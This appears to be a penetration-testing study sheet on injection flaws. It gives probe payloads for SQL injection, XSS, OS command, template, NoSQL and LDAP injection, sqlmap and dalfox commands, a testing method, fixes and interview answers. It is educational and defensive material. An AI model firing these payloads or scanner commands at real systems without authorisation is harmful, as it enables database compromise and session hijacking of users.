# A05:2025 Injection

**One line:** untrusted data is interpreted as code or a command by an interpreter. Includes SQL, NoSQL, OS command, LDAP, template and XSS.

| Field | Value |
| --- | --- |
| CWE | 89 SQLi, 79 XSS, 78 OS Command, 94 Code, 77 Command, 90 LDAP, 943 NoSQL, 1336 Template |
| ATT&CK | T1190, T1059 Command and Scripting Interpreter |
| Typical CVSS | XSS 6.1, SQLi 8.8 to 9.8, RCE 9.8 |

## SQL injection

| Type | Signal | Probe |
| --- | --- | --- |
| Error-based | DB error in response | `'` then `"` |
| Union-based | Data returned in page | `' ORDER BY n-- -`, then `' UNION SELECT NULL,...-- -` |
| Boolean blind | Page differs true vs false | `' AND 1=1-- -` vs `' AND 1=2-- -` |
| Time blind | Response delay | `' AND SLEEP(5)-- -` (MySQL), `pg_sleep(5)` (Postgres) |
| Out-of-band | DNS or HTTP callback | DB-specific functions to your listener |

## XSS

| Type | Where it lives | Probe |
| --- | --- | --- |
| Reflected | Request echoed in response | `"><svg onload=alert(document.domain)>` |
| Stored | Saved then shown to others | same, in profile, comment, filename |
| DOM | Client-side sink (`innerHTML`, `eval`, `location`) | `#<img src=x onerror=alert(1)>` |

Impact beyond `alert`: act as the user, read page data, change UI to phish credentials. `HttpOnly` blocks cookie theft only.

## Other injection

- **OS command:** `; id`, `$(id)`, `| whoami`, delayed `; sleep 5`
- **SSTI:** `{{7*7}}` gives 49 (Jinja2/Twig), `${7*7}` (Freemarker, EL); identify the engine first
- **NoSQL:** `{"user":{"$ne":null},"pass":{"$ne":null}}`
- **LDAP:** `*)(uid=*))(|(uid=*`
- **Header and CRLF injection, log injection, XPath, CSV formula injection**

## Test steps

1. List every input: query, body, headers, cookies, filenames, JSON keys.
2. Send a single quote, a template probe and a harmless command probe; compare responses.
3. Confirm with two independent signals (for example boolean plus time).
4. Extract the minimum data needed to prove impact (database version, current user), then stop.

## PoC patterns

```bash
sqlmap -r request.txt -p id --batch --level 2 --risk 1     # confirm after manual detection
sqlmap -r request.txt -p id --dbs --batch                   # lab only
dalfox url "https://target/search?q=FUZZ"                   # XSS scanning
```

## Fix

Parameterised queries and ORM safe APIs; allowlist input; context-aware output encoding; CSP; avoid shells (pass argument arrays); sandbox or disable template evaluation of user input; least-privilege database accounts.

## Interview one-liners

- Why escaping quotes is not a fix: it is fragile; parameterisation separates code from data.
- Stored versus reflected XSS: stored persists and hits other users without a crafted link.

## Lab evidence

- [ ] Target: ______ | Finding ID: ______ | Evidence: `evidence/web/`
